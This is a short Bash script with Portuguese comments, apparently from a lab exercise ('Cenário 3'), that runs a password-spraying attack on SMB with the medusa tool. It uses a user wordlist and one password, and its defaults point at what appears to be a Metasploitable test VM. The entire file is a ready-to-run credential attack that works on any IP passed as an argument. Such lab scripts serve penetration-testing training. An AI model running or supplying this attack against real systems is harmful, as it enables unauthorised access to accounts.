#!/bin/bash
# Cenário 3: Password Spraying em SMB com Medusa
# Uso: ./ataque_smb.sh <IP_ALVO> <SENHA_TESTE>

TARGET=${1:-192.168.56.101}
PASS=${2:-msfadmin}

echo "[*] Executando Password Spraying SMB em $TARGET com a senha '$PASS'..."
medusa -h "$TARGET" -U ../wordlists/users.txt -p "$PASS" -M smbnt -t 4
